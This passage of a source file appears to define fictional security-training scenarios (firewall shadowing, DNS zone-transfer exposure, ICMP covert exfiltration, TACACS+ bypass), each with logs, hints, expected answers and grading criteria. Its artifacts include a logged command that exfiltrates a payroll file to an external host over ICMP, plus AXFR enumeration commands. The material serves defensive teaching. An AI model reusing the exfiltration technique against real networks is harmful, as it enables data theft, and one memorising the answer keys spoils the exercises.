      'Reveals unnecessary public NAT exposure compounding the overbroad object-group rule.',
    containmentSteps: [
      'Remove `port-object range 6000 7000` from `OG-WEB-PORTS` (or place explicit deny rules above line 1) and run `clear conn address 172.16.40.25` on ASA-EDGE-01.',
      'Audit Redis logs on DMZ-CACHE-02 to confirm Redis AUTH rejected all commands from 198.51.100.63.',
    ],
    remediationSteps: [
      'Replace `network-object 172.16.40.0 255.255.255.0` in `OG-DMZ-PUBLIC-WEB` with explicit host entries (`network-object host 172.16.40.10`) so internal DMZ tiers are excluded.',
      'Remove the unneeded static `(dmz,outside)` NAT translation on `OBJ-DMZ-CACHE-02` (`172.16.40.25`).',
      'Require automated object-group expansion and shadow-rule checks prior to committing ASA policy changes.',
    ],
    recoverySteps: [
      'Verify DMZ-WEB-01 (`172.16.40.10:443`) remains reachable externally and retains local DMZ connectivity to `172.16.40.25:6379`.',
    ],
    verificationSteps: [
      'Run `packet-tracer input outside tcp 198.51.100.63 51000 203.0.113.25 6379` on ASA-EDGE-01 to verify traffic is dropped while `203.0.113.10 443` is permitted.',
      'Inspect `show access-list OUTSIDE-IN` to confirm zero expanded rules permit non-web hosts or wide port ranges.',
    ],
    keyTakeaways: [
      'Modifying shared firewall object-groups silently expands every top-of-ACL rule referencing them, shadowing explicit deny rules appended at the bottom.',
      'Backend DMZ cache and database nodes should never carry public static NAT mappings or reside in public web object-groups.',
    ],
    cybersecurityConcepts: ['Firewall Rule Shadowing', 'Cisco ASA Object-Group Hygiene', 'Least-Privilege DMZ Exposure'],
  },
  {
    code: 'DNS',
    domain: 'DNS and TLS Security',
    environment: 'Enterprise Split-Horizon DNS & Recursive Resolver Tier (BIND9 / TLS)',
    titles: {
      Easy: 'Open Recursive DNS Resolver and Zone Transfer Exposure on External NS',
      Medium: 'Unauthenticated AXFR Zone Transfer and Expired DNSSEC RRSIG Outage',
      Hard: 'Split-Horizon DNS View Fallthrough Leaking Internal Records and Open Recursion',
      Expert: 'Authoritative AXFR Leak Combined with Weak TLSv1.0/mTLS Bypass on Internal API Ingress',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Perimeter IDS flagged external host 198.51.100.211 pulling the complete `corp.example.internal` zone inventory over TCP/53 from edge nameserver NS-EXT-01 (203.0.113.53) and immediately probing internal staging gateway 203.0.113.84:443.',
    objective:
      'Identify the BIND9 configuration flaws on NS-EXT-01 that exposed internal DNS records and recursion to external clients, and prescribe complete DNS hardening steps.',
    coreArtifacts: [
      {
        label: 'NS-EXT-01 BIND9 named.conf Excerpt',
        category: 'BIND9 DNS Config',
        formatHint: 'config',
        content: [
          'acl "internal-nets" { 10.0.0.0/8; 172.16.0.0/12; };',
          'options {',
          '  listen-on port 53 { 203.0.113.53; 10.10.53.10; };',
          '  recursion yes;',
          '  allow-recursion { any; };',
          '  allow-transfer { any; };',
          '};',
          'zone "corp.example.internal" {',
          '  type master;',
          '  file "/etc/bind/zones/db.corp.example.internal";',
          '};',
        ].join('\n'),
      },
      {
        label: 'NS-EXT-01 Query and Zone Transfer Log',
        category: 'DNS Server Log',
        formatHint: 'syslog',
        content: [
          '2026-11-24T04:19:11Z NS-EXT-01 named[1120]: client @0x7f9a 198.51.100.211#49822 (corp.example.internal): transfer of "corp.example.internal/IN": AXFR started (serial 2026112401)',
          '2026-11-24T04:19:11Z NS-EXT-01 named[1120]: client @0x7f9a 198.51.100.211#49822 (corp.example.internal): transfer of "corp.example.internal/IN": AXFR ended: 148 records sent',
          '2026-11-24T04:19:25Z NS-EXT-01 named[1120]: client @0x7f9a 198.51.100.211#55100 (isc.org): query: isc.org IN ANY +E(0) (203.0.113.53)',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'Secondary DNS Replica Inventory',
        category: 'DNS Architecture Notes',
        formatHint: 'config',
        content: [
          '# Authorized Secondary Nameservers:',
          '# Public zones secondary: NS-EXT-02 (203.0.113.54) using TSIG key "tsig-ext-sync"',
          '# Internal zones secondary: NS-INT-02 (10.10.53.11) using TSIG key "tsig-int-sync"',
          '# External DMZ resolver: NS-EXT-01 (203.0.113.53) — public authoritative view only',
        ].join('\n'),
      },
      {
        label: 'Staging Ingress TLS Handshake Log (203.0.113.84)',
        category: 'TLS Gateway Log',
        formatHint: 'syslog',
        content: [
          '2026-11-24T04:19:42Z STG-GW-01 envoy[2810]: src=198.51.100.211 sni="stg-admin.corp.example.internal" tls_version=TLSv1.3 client_cert=MISSING action=REJECT_403_MTLS_REQUIRED',
          '2026-11-24T04:19:44Z STG-GW-01 envoy[2810]: src=198.51.100.211 sni="vpn-dr.corp.example.internal" tls_version=TLSv1.3 client_cert=MISSING action=REJECT_403_MTLS_REQUIRED',
        ].join('\n'),
      },
      {
        label: 'Perimeter Firewall DNS Rule Summary',
        category: 'Firewall Policy',
        formatHint: 'firewall',
        content: [
          'rule 15 permit udp any host 203.0.113.53 eq 53',
          'rule 16 permit tcp any host 203.0.113.53 eq 53',
          '# TCP/53 required for EDNS0 large DNSSEC responses, relying on BIND9 ACLs to block AXFR.',
        ].join('\n'),
      },
      {
        label: 'DNS Change Audit Trail',
        category: 'Configuration Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-11-23T22:14:00Z git-commit 9a41c2e: Consolidated internal and external zones onto NS-EXT-01 during VM migration without BIND view isolation.',
          '2026-11-23T22:15:10Z git-commit 9a41c2e: Set temporary allow-transfer { any; } and allow-recursion { any; } during migration troubleshooting.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Dual-interface nameserver NS-EXT-01 reachable externally on 203.0.113.53 and internally on 10.10.53.10.',
      nodes: [
        { id: 'probe', label: 'External Host 198.51.100.211', type: 'cloud', ipOrCidr: '198.51.100.211', zone: 'Internet', evidenceIds: ['ev-2'] },
        { id: 'ns1', label: 'NS-EXT-01', type: 'server', ipOrCidr: '203.0.113.53', zone: 'DMZ DNS', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'ns2', label: 'NS-INT-02', type: 'server', ipOrCidr: '10.10.53.11', zone: 'Internal DNS', evidenceIds: ['ev-1'] },
        { id: 'stggw', label: 'STG-GW-01', type: 'server', ipOrCidr: '203.0.113.84', zone: 'Staging Edge', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'probe', to: 'ns1', label: 'TCP/UDP 53', protocol: 'DNS/AXFR' },
        { from: 'ns1', to: 'ns2', label: 'Internal Zone Sync', protocol: 'TCP/53' },
        { from: 'probe', to: 'stggw', label: 'SNI Enumeration', protocol: 'TLS/443' },
      ],
    },
    hints: [
      'Look at the global options block in named.conf on NS-EXT-01 to see who can request zone transfers and recursive queries.',
      'Notice also that `corp.example.internal` is loaded globally on a server listening on public IP 203.0.113.53 without split-horizon views.',
      'Disable global allow-transfer (restricting transfers to TSIG-authenticated secondaries), disable open recursion for external clients, and isolate internal zones onto internal resolvers or strict split-horizon views.',
    ],
    expectedAnswer:
      'NS-EXT-01 configured `allow-transfer { any; };`, `recursion yes;`, and `allow-recursion { any; };` globally while listening on public IP 203.0.113.53 and hosting internal zone `corp.example.internal` without split-horizon `view` isolation (or dedicated internal-only DNS infrastructure). This allowed 198.51.100.211 to dump all 148 internal records via AXFR over TCP/53 and abuse NS-EXT-01 as an open recursive amplifier. Set `allow-transfer { none; };` globally and permit zone transfers strictly to authorized secondary IPs authenticated with TSIG keys (`key tsig-ext-sync` / `tsig-int-sync`), disable recursion on external authoritative views/servers (`recursion no;` or `allow-recursion { internal-nets; };`), and separate `corp.example.internal` onto internal-only nameservers (or strict `match-clients { internal-nets; }` BIND views).',
    evaluationCriteria: [
      'Identify all three BIND9 misconfigurations on NS-EXT-01: `allow-transfer { any; }`, `allow-recursion { any; }`, and exposing `corp.example.internal` on public listener `203.0.113.53` without split-horizon isolation.',
      'Correlate DNS logs showing 198.51.100.211 completing an AXFR of 148 records and sending recursive `ANY` amplification queries.',
      'Prescribe TSIG-authenticated secondary transfers (`allow-transfer { none; }` default), disabling external recursion, and isolating internal DNS zones.',
    ],
    incidentSummary:
      'External host 198.51.100.211 exfiltrated 148 internal records from `corp.example.internal` via an unauthenticated AXFR zone transfer on NS-EXT-01 (203.0.113.53) and tested recursive amplification queries before probing discovered internal hostnames.',
    rootCause:
      'NS-EXT-01 consolidated internal and external DNS onto a public-facing BIND9 instance with `allow-transfer { any; };`, `allow-recursion { any; };`, and no split-horizon `view` ACLs (`internal-nets` was defined but never applied), exposing both full zone transfers and open recursion to the internet.',
    primaryFinding1:
      'Defines `internal-nets` ACL in `named.conf` but sets `allow-recursion { any; };` and `allow-transfer { any; };` while loading `corp.example.internal` globally on `203.0.113.53`.',
    primaryConclusion1:
      'Leaves internal DNS zones and recursive resolution completely open to arbitrary internet hosts.',
    primaryFinding2:
      'Logs `198.51.100.211` completing an AXFR transfer of 148 records from `corp.example.internal` followed by an external `isc.org IN ANY` recursive query.',
    primaryConclusion2:
      'Confirms both internal topology disclosure and open-resolver abuse.',
    extraFinding3:
      'Lists only NS-EXT-02 (`203.0.113.54`, TSIG key `tsig-ext-sync`) and NS-INT-02 (`10.10.53.11`, TSIG key `tsig-int-sync`) as authorized zone-transfer secondaries and designates `NS-EXT-01` (`203.0.113.53`) for the public authoritative view only.',
    extraConclusion3:
      'Confirms that `allow-transfer { any; }` and hosting `corp.example.internal` globally on `NS-EXT-01` violated the documented DNS architecture and identifies the exact TSIG-authenticated secondaries to allowlist.',
    containmentSteps: [
      'Update `named.conf` immediately to `allow-transfer { none; };` and `allow-recursion { internal-nets; };`, then run `rndc reconfig` on NS-EXT-01.',
      'Review all 148 records in `corp.example.internal` to verify no other internet-reachable endpoints lack mTLS or perimeter IP filtering.',
    ],
    remediationSteps: [
      'Separate authoritative external DNS from internal corporate DNS servers (or enforce BIND9 split-horizon `view "internal"` with `match-clients { internal-nets; };` and `view "external"` with `recursion no;`).',
      'Restrict zone transfers per-zone strictly to authorized secondary IPs (203.0.113.54 / 10.10.53.11) protected by HMAC-SHA256 TSIG keys.',
      'Enable Response Rate Limiting (RRL) and `minimal-responses yes;` on authoritative external DNS listeners while keeping TCP/53 open for legitimate EDNS0/DNSSEC queries.',
    ],
    recoverySteps: [
      'Reload BIND9 zones, verify TSIG zone replication to NS-EXT-02 and NS-INT-02, and monitor query logs for residual enumeration.',
    ],
    verificationSteps: [
      'Run `dig @203.0.113.53 corp.example.internal AXFR` and `dig @203.0.113.53 example.org A` from an external test host and verify both return `REFUSED`.',
      'Confirm internal clients in `10.0.0.0/8` still resolve `corp.example.internal` normally via internal resolvers.',
    ],
    keyTakeaways: [
      'Perimeter firewalls must permit TCP/53 for standard large DNS/DNSSEC responses, meaning AXFR protection must be enforced via `allow-transfer` and TSIG inside the DNS server.',
      'Never host internal corporate zones on a public-facing authoritative nameserver without strict architectural separation or split-horizon view ACLs.',
    ],
    cybersecurityConcepts: ['DNS AXFR Zone Transfer Hardening', 'Split-Horizon DNS Isolation', 'Open Recursive Resolver Mitigation'],
  },
  {
    code: 'PKT',
    domain: 'Packet Forensics',
    environment: 'Enterprise SOC Packet Capture Sensor (Zeek / tcpdump)',
    titles: {
      Easy: 'Cleartext HTTP Basic Auth Credential Exposure in Captured Internal Traffic',
      Medium: 'DNS Tunneling Exfiltration Identified Through High-Entropy TXT Subdomain Queries',
      Hard: 'Chunked ICMP Echo Payload Exfiltration Bypassing Egress Proxy Controls',
      Expert: 'Multi-Flow Packet Forensics Correlating SMB Lateral Staging and ICMP Data Exfiltration',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Egress sensor ZEEK-TAP-01 on VLAN 40 captured anomalous periodic traffic leaving finance workstation FIN-WS-19 (10.40.15.19) toward external IP 198.51.100.175 even though outbound HTTP/HTTPS is blocked except via corporate proxy 10.40.0.80.',
    objective:
      'Examine the packet capture decode and Zeek logs to identify the covert exfiltration channel operating from 10.40.15.19, determine what occurred, and specify network and host remediation.',
    coreArtifacts: [
      {
        label: 'ZEEK-TAP-01 Packet Decode Excerpt (tcpdump -vvv -X)',
        category: 'Packet Capture',
        formatHint: 'pcap',
        content: [
          '13:40:01.104210 IP (tos 0x0, ttl 64, id 21041, proto ICMP (1), length 124) 10.40.15.19 > 198.51.100.175: ICMP echo request, id 0x4242, seq 1, length 104',
          '  0x0020:  4558 4631 7c71 345f 7061 7972 6f6c 6c2e  EXF1|q4_payroll.',
          '  0x0030:  6373 767c 6368 756e 6b3d 3030 312f 3034  csv|chunk=001/04',
          '13:40:01.138902 IP (tos 0x0, ttl 53, id 9012, proto ICMP (1), length 40) 198.51.100.175 > 10.40.15.19: ICMP echo reply, id 0x4242, seq 1, length 20',
          '  0x0020:  4143 4b7c 3030 3100 0000 0000            ACK|001.....',
          '13:40:02.105118 IP (tos 0x0, ttl 64, id 21042, proto ICMP (1), length 124) 10.40.15.19 > 198.51.100.175: ICMP echo request, id 0x4242, seq 2, length 104',
        ].join('\n'),
      },
      {
        label: 'Edge Firewall ICMP Policy and Zeek conn.log',
        category: 'Flow & Firewall Telemetry',
        formatHint: 'syslog',
        content: [
          '# FW-EDGE-02 Egress Policy Excerpt (outbound HTTP/HTTPS permitted only from proxy 10.40.0.80):',
          'rule 20 permit tcp host 10.40.0.80 any eq 443',
          'rule 25 permit icmp 10.40.0.0/16 any',
          'rule 30 deny tcp 10.40.0.0/16 any',
          '# Zeek conn.log:',
          '2026-11-25T13:40:01Z uid=Ch9kL1 orig=10.40.15.19 resp=198.51.100.175 proto=icmp service=- duration=48.1s orig_pkts=48 orig_ip_bytes=5952 resp_pkts=48 resp_ip_bytes=1920',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'FIN-WS-19 EDR Process Telemetry (10.40.15.19)',
        category: 'Endpoint Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-11-25T13:39:58Z edr-agent[902]: host=FIN-WS-19 user=CORP\\mchen pid=6612 cmd="python3 /tmp/.sync_diag.py --target 198.51.100.175 --file /home/mchen/exports/q4_payroll.csv"',
          '2026-11-25T13:39:58Z edr-agent[902]: raw_socket=AF_INET/SOCK_RAW/IPPROTO_ICMP opened by pid=6612 (cap_net_raw granted on python3 binary)',
        ].join('\n'),
      },
      {
        label: 'Corporate Web Proxy Access Log (10.40.0.80)',
        category: 'Proxy Log',
        formatHint: 'syslog',
        content: [
          '2026-11-25T13:38:12Z squid[2040]: client=10.40.15.19 CONNECT 198.51.100.175:443 TCP_DENIED/403 (Uncategorized IP literal blocked)',
          '2026-11-25T13:39:10Z squid[2040]: client=10.40.15.19 GET https://portal.corp.example/health TCP_TUNNEL/200',
        ].join('\n'),
      },
      {
        label: 'VLAN 40 Normal Ping Baseline Sample',
        category: 'Network Baseline Log',
        formatHint: 'pcap',
        content: [
          '13:35:00.002100 IP 10.40.15.20 > 10.40.0.1: ICMP echo request, id 0x010a, seq 1, length 64 (standard 0x10-0x37 Linux ping pattern)',
          '13:35:00.002410 IP 10.40.0.1 > 10.40.15.20: ICMP echo reply, id 0x010a, seq 1, length 64 (echoed identical payload)',
        ].join('\n'),
      },
      {
        label: 'FIN-WS-19 Linux Capabilities Audit',
        category: 'Host Audit Log',
        formatHint: 'config',
        content: [
          '$ getcap /usr/bin/python3.11',
          '/usr/bin/python3.11 cap_net_raw=ep',
          '# Applied 2026-11-04 under change ticket CHG-4410',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Workstation FIN-WS-19 (10.40.15.19) on VLAN 40 monitored by ZEEK-TAP-01 behind FW-EDGE-02.',
      nodes: [
        { id: 'ws19', label: 'FIN-WS-19', type: 'endpoint', ipOrCidr: '10.40.15.19', zone: 'Finance VLAN 40', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'tap1', label: 'ZEEK-TAP-01', type: 'server', ipOrCidr: '10.40.0.5', zone: 'SPAN Sensor', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'fw2', label: 'FW-EDGE-02', type: 'firewall', ipOrCidr: '10.40.0.1', zone: 'Perimeter', evidenceIds: ['ev-2'] },
        { id: 'ext1', label: 'External Host 198.51.100.175', type: 'cloud', ipOrCidr: '198.51.100.175', zone: 'Internet', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'ws19', to: 'fw2', label: 'VLAN 40 Egress', protocol: 'ICMP' },
        { from: 'fw2', to: 'tap1', label: 'Mirror Port', protocol: 'SPAN' },
        { from: 'fw2', to: 'ext1', label: 'WAN Uplink', protocol: 'ICMP Type 8/0' },
      ],
    },
    hints: [
      'Inspect the ASCII/hex payload inside the ICMP echo requests and compare the echo reply length against normal ping behavior.',
      'Correlate FW-EDGE-02 rule 25 (`permit icmp 10.40.0.0/16 any`) with the asymmetric request/reply byte counts in Zeek conn.log.',
      'Isolate FIN-WS-19 (10.40.15.19), block unrestricted outbound ICMP to the internet on FW-EDGE-02, remove cap_net_raw from python3, and initiate data-breach response for q4_payroll.csv.',
    ],
    expectedAnswer:
      'Workstation FIN-WS-19 (10.40.15.19) exfiltrated `q4_payroll.csv` to external host 198.51.100.175 over an asymmetric covert ICMP tunneling channel (`id 0x4242`, 48 chunks carrying `EXF1|q4_payroll.csv|chunk=...` in 104-byte ICMP Echo Requests while receiving 20-byte `ACK|001` Echo Replies). This bypassed the corporate web proxy (10.40.0.80) because FW-EDGE-02 rule 25 permitted unrestricted outbound ICMP (`permit icmp 10.40.0.0/16 any`). Isolate FIN-WS-19 (`10.40.15.19`) immediately, block 198.51.100.175 and restrict outbound ICMP from user VLANs on FW-EDGE-02 (permitting ICMP echo only from authorized network management hosts or enforcing strict ICMP payload inspection), revoke unnecessary `cap_net_raw` capabilities on endpoint binaries, and trigger incident/data-exposure response for `q4_payroll.csv`.',
    evaluationCriteria: [
      'Identify covert ICMP Echo Request/Reply tunneling from 10.40.15.19 to 198.51.100.175 (`id 0x4242`, asymmetric payload sizes, `EXF1|q4_payroll.csv` ASCII chunks and `ACK|` replies).',
      'Explain how FW-EDGE-02 rule 25 (`permit icmp 10.40.0.0/16 any`) enabled proxy bypass after direct HTTPS was blocked.',
      'Specify endpoint isolation of 10.40.15.19, restricting outbound internet ICMP on FW-EDGE-02, removing `cap_net_raw` / unauthorized scripts, and initiating breach notification assessment for `q4_payroll.csv`.',
    ],
    incidentSummary:
      'Finance workstation FIN-WS-19 (10.40.15.19) used a custom ICMP tunneling channel to exfiltrate 48 chunks of `q4_payroll.csv` to 198.51.100.175, exploiting an unrestricted outbound ICMP rule on FW-EDGE-02.',
    rootCause:
      'FW-EDGE-02 rule 25 permitted arbitrary outbound ICMP from Finance VLAN 40 (`10.40.0.0/16`) to `any` without payload inspection, allowing compromised workstation `FIN-WS-19` (`10.40.15.19`) to tunnel `q4_payroll.csv` chunks over custom ICMP Echo Requests to `198.51.100.175` despite TCP egress being restricted to corporate proxy `10.40.0.80`.',
    primaryFinding1:
      'Reveals 104-byte ICMP Echo Requests (`id 0x4242`) carrying `EXF1|q4_payroll.csv|chunk=001/04...` to `198.51.100.175` paired with 20-byte `ACK|001` Echo Replies instead of standard mirrored ping payloads.',
    primaryConclusion1:
      'Proves active, reliable chunked file exfiltration over ICMP rather than normal diagnostic pings.',
    primaryFinding2:
      'Shows FW-EDGE-02 `rule 25 permit icmp 10.40.0.0/16 any` and Zeek recording 48 packets (5,952 request bytes vs 1,920 reply bytes) to `198.51.100.175`.',
    primaryConclusion2:
      'Explains how the exfiltration bypassed TCP egress blocks and quantifies the completed transfer.',
    extraFinding3:
      'Logs `python3 /tmp/.sync_diag.py --target 198.51.100.175 --file /home/mchen/exports/q4_payroll.csv` (PID 6612) opening `AF_INET/SOCK_RAW/IPPROTO_ICMP` via `cap_net_raw` granted on `python3`.',
    extraConclusion3:
      'Pinpoints the host execution artifact and Linux raw-socket capability enabling custom ICMP framing.',
    containmentSteps: [
      'Quarantine FIN-WS-19 (10.40.15.19) from VLAN 40 while preserving memory/disk forensics and block `198.51.100.175` at FW-EDGE-02.',
      'Escalate confirmed exposure of `q4_payroll.csv` (all 48 chunks acknowledged) to Incident Response and Data Privacy teams.',
    ],
    remediationSteps: [
      'Remove `rule 25 permit icmp 10.40.0.0/16 any` on FW-EDGE-02; deny direct internet ICMP echo from user workstations (allowing internal gateway ping and authorized NMS diagnostics only).',
      'Enable IDS/Zeek anomaly rules alerting on asymmetric ICMP echo request/reply lengths and non-standard ICMP payload entropy.',
      'Revoke `cap_net_raw` from general-purpose interpreters (`setcap -r /usr/bin/python3.11`) across all Linux workstations and reimage FIN-WS-19.',
    ],
    recoverySteps: [
      'Restore clean workstation image for user `mchen`, rotate user credentials, and verify internal gateway diagnostics remain functional.',
    ],
    verificationSteps: [
      'Attempt an outbound `ping -c 2 198.51.100.1` from a test host on VLAN 40 (`10.40.15.0/24`) and confirm FW-EDGE-02 drops and logs the packet.',
      'Audit all Linux endpoints with `getcap -r / 2>/dev/null` to verify zero interpreters retain `cap_net_raw`.',
    ],
    keyTakeaways: [
      'Standard RFC 792 ICMP Echo Replies mirror the exact request payload; asymmetric request/reply sizes and custom ASCII headers are classic signatures of covert ICMP C2/exfiltration.',
      'High-sensitivity user VLANs should never have unrestricted outbound internet ICMP access, and general interpreters must never hold `cap_net_raw`.',
    ],
    cybersecurityConcepts: ['ICMP Covert Channel Forensics', 'Egress Protocol Filtering', 'Linux Capability Hardening'],
  },
  {
    code: 'AAA',
    domain: 'AAA, TACACS+ and RADIUS',
    environment: 'Enterprise Core Network AAA & Cisco ISE Infrastructure',
    titles: {
      Easy: 'Fail-Open AAA Fallback Permitting Unauthenticated VTY Access',
      Medium: 'Missing TACACS+ Command Authorization Allowing Privilege-15 Config Tampering by Junior NOC Role',
      Hard: 'RADIUS Shared-Secret Mismatch and Local Privilege-15 Fallback Elevating Read-Only Auditor',
      Expert: 'Multi-Tier TACACS+ Authorization Bypass Across VTY Exec and Privilege-15 Config Commands',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Read-only NOC trainee account `noc_readonly` logged into distribution router DIST-RTR-02 (10.30.0.2) from jump host 10.10.60.15 and successfully modified OSPF interface costs and ACLs, despite Cisco ISE (10.10.50.10) restricting `noc_readonly` to `show` commands in its TACACS+ command set.',
    objective:
      'Determine why DIST-RTR-02 permitted `noc_readonly` to execute configuration commands without TACACS+ command enforcement and specify the exact IOS-XE AAA fixes.',
    coreArtifacts: [
      {
        label: 'DIST-RTR-02 Running AAA and VTY Configuration',
        category: 'Cisco IOS-XE Config',
        formatHint: 'config',
        content: [
          'aaa new-model',
          'tacacs server ISE-PSN-01',
          ' address ipv4 10.10.50.10',
          ' key 7 070C285F4D061A0A19',
          'aaa group server tacacs+ GRP-ISE',
          ' server name ISE-PSN-01',
          '!',
          'aaa authentication login default group GRP-ISE local',
          'aaa authorization exec default group GRP-ISE local',
          'aaa accounting commands 15 default start-stop group GRP-ISE',
          '!',
          'line vty 0 4',
          ' transport input ssh',
        ].join('\n'),
      },
      {
        label: 'Cisco ISE TACACS+ Live Log and Router Syslog',
        category: 'AAA Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-11-26T10:15:04Z ISE-PSN-01 tacacs-authz: user=noc_readonly nas=10.30.0.2 client=10.10.60.15 service=shell Returned_AVPair="priv-lvl=15" cmd_set="RO-SHOW-ONLY" status=PASS',
          '2026-11-26T10:15:19Z DIST-RTR-02 %SYS-5-CONFIG_I: Configured from console by noc_readonly on vty0 (10.10.60.15)',
          '2026-11-26T10:15:19Z ISE-PSN-01 tacacs-acct: user=noc_readonly nas=10.30.0.2 cmd="configure terminal" (Note: 0 TACACS+ command authorization requests received from 10.30.0.2)',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'ISE Shell Profile Policy Note (10.10.50.10)',
        category: 'IAM Policy Definition',
        formatHint: 'config',
        content: [
          'ShellProfile: NOC_TIER1_SHELL -> defaultPrivilege=15 (intended to rely on per-command TACACS+ authorization to block config)',
          'CommandSet: RO-SHOW-ONLY -> permit "show *", permit "ping *", deny_all_other=TRUE',
          'Reference Router DIST-RTR-01 includes: aaa authorization config-commands + aaa authorization commands 15 default group GRP-ISE local',
        ].join('\n'),
      },
      {
        label: 'DIST-RTR-02 Command Accounting Stream',
        category: 'AAA Accounting Log',
        formatHint: 'syslog',
        content: [
          '2026-11-26T10:15:14Z DIST-RTR-02 %AAA-6-ACCT_CMD: user=noc_readonly priv=15 cmd="configure terminal"',
          '2026-11-26T10:15:17Z DIST-RTR-02 %AAA-6-ACCT_CMD: user=noc_readonly priv=15 cmd="interface Gi0/0/1 ; ip ospf cost 5000"',
        ].join('\n'),
      },
      {
        label: 'TACACS+ Transport Reachability Check',
        category: 'Network Telemetry',
        formatHint: 'syslog',
        content: [
          'DIST-RTR-02# show tacacs',
          'Tacacs+ Server : ISE-PSN-01 (10.10.50.10 port 49) Socket opens: 44, Failures: 0, Status: ALIVE',
          '# Confirms TCP/49 connectivity was healthy throughout the incident (not a failover event).',
        ].join('\n'),
      },
      {
        label: 'OSPF Neighbor Adjacency Cost Alert',
        category: 'Routing Log',
        formatHint: 'syslog',
        content: [
          '2026-11-26T10:15:18Z CORE-RTR-01 %OSPF-5-SPF_RUN: Metric shift on link to DIST-RTR-02 (10.30.0.2) from cost 10 to cost 5000; ECMP path withdrawn.',
          '2026-11-26T10:16:00Z NMS-01 alert: Secondary uplink utilization spiked to 89% following manual cost edit on DIST-RTR-02.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Jump host 10.10.60.15 managing DIST-RTR-02 (10.30.0.2) backed by Cisco ISE TACACS+ server 10.10.50.10.',
      nodes: [
        { id: 'jump', label: 'MGMT-JUMP-01', type: 'endpoint', ipOrCidr: '10.10.60.15', zone: 'Mgmt Zone', evidenceIds: ['ev-2'] },
        { id: 'rtr2', label: 'DIST-RTR-02', type: 'router', ipOrCidr: '10.30.0.2', zone: 'Distribution', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'ise1', label: 'ISE-PSN-01', type: 'server', ipOrCidr: '10.10.50.10', zone: 'Security Core', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'jump', to: 'rtr2', label: 'SSH VTY', protocol: 'TCP/22' },
        { from: 'rtr2', to: 'ise1', label: 'TACACS+', protocol: 'TCP/49' },
      ],
    },
    hints: [
      'Compare the `aaa authorization` statements on DIST-RTR-02 against the privilege level returned by ISE during exec login.',
      'Notice that ISE returned `priv-lvl=15` expecting per-command authorization, yet ISE received zero command authorization queries from 10.30.0.2.',
      'Configure `aaa authorization config-commands` and `aaa authorization commands 0/1/15 default group GRP-ISE local` on DIST-RTR-02 (and ensure a redundant ISE PSN + least-privilege shell profile).',
    ],
    expectedAnswer:
      'DIST-RTR-02 configured `aaa authorization exec default group GRP-ISE local` and command accounting, but omitted `aaa authorization config-commands` and `aaa authorization commands 15 default group GRP-ISE local` (as well as privilege levels 0 and 1). Because Cisco ISE’s shell profile granted `priv-lvl=15` expecting the router to query TACACS+ before executing each command, IOS-XE placed `noc_readonly` directly into unrestricted privilege-15 exec mode without consulting ISE’s `RO-SHOW-ONLY` command set. Enable `aaa authorization config-commands` and `aaa authorization commands 1 default group GRP-ISE local` plus `aaa authorization commands 15 default group GRP-ISE local` on DIST-RTR-02 (ensuring VTY lines enforce command authorization), roll back the unauthorized OSPF cost change on Gi0/0/1, and add a secondary ISE PSN for redundancy.',
    evaluationCriteria: [
      'Identify that DIST-RTR-02 omitted `aaa authorization config-commands` and `aaa authorization commands 15 default group GRP-ISE local` while ISE shell authorization granted `priv-lvl=15`.',
      'Correlate ISE logs showing `Returned_AVPair="priv-lvl=15"` with zero incoming TACACS+ command authorization requests when `noc_readonly` ran `configure terminal`.',
      'Specify adding `aaa authorization config-commands` and `aaa authorization commands 1/15 default group GRP-ISE local`, rolling back the OSPF cost drift, and verifying `configure terminal` is denied for `noc_readonly`.',
    ],
    incidentSummary:
      'Read-only user `noc_readonly` entered configuration mode and altered OSPF link costs on DIST-RTR-02 (10.30.0.2) because the router lacked TACACS+ per-command and config-command authorization statements despite ISE assigning `priv-lvl=15`.',
    rootCause:
      'In Cisco IOS-XE, TACACS+ command sets defined on Cisco ISE (10.10.50.10) are enforced only if the router explicitly requests per-command authorization. DIST-RTR-02 configured `aaa authorization exec` and `aaa accounting commands 15`, but omitted `aaa authorization config-commands` and `aaa authorization commands 15 default group GRP-ISE local`, granting full privilege-15 execution locally after shell login.',
    primaryFinding1:
      'Includes `aaa authorization exec` and `aaa accounting commands 15` on DIST-RTR-02, but omits all `aaa authorization commands` and `aaa authorization config-commands` lines.',
    primaryConclusion1:
      'Explains why IOS-XE never queried ISE before executing privilege-15 or `configure terminal` commands.',
    primaryFinding2:
      'Shows ISE returning `priv-lvl=15` with `cmd_set="RO-SHOW-ONLY"` during login, followed by `noc_readonly` configuring DIST-RTR-02 with 0 command-authorization queries hitting ISE.',
    primaryConclusion2:
      'Proves that missing router-side command authorization bypassed the ISE read-only policy.',
    extraFinding3:
      'Confirms ISE ShellProfile `NOC_TIER1_SHELL` assigns `defaultPrivilege=15` expecting per-command authorization under `RO-SHOW-ONLY`, while reference router `DIST-RTR-01` enforces `aaa authorization config-commands` and `aaa authorization commands 15 default group GRP-ISE local`.',
    extraConclusion3:
      'Highlights the exact baseline configuration delta between `DIST-RTR-02` and compliant peer `DIST-RTR-01`.',
    containmentSteps: [
      'Terminate `noc_readonly` VTY sessions on DIST-RTR-02 and restore the baseline OSPF cost (`ip ospf cost 10`) on `Gi0/0/1`.',
      'Audit all routers in the distribution tier for missing `aaa authorization commands` and `aaa authorization config-commands` stanzas.',
    ],
    remediationSteps: [
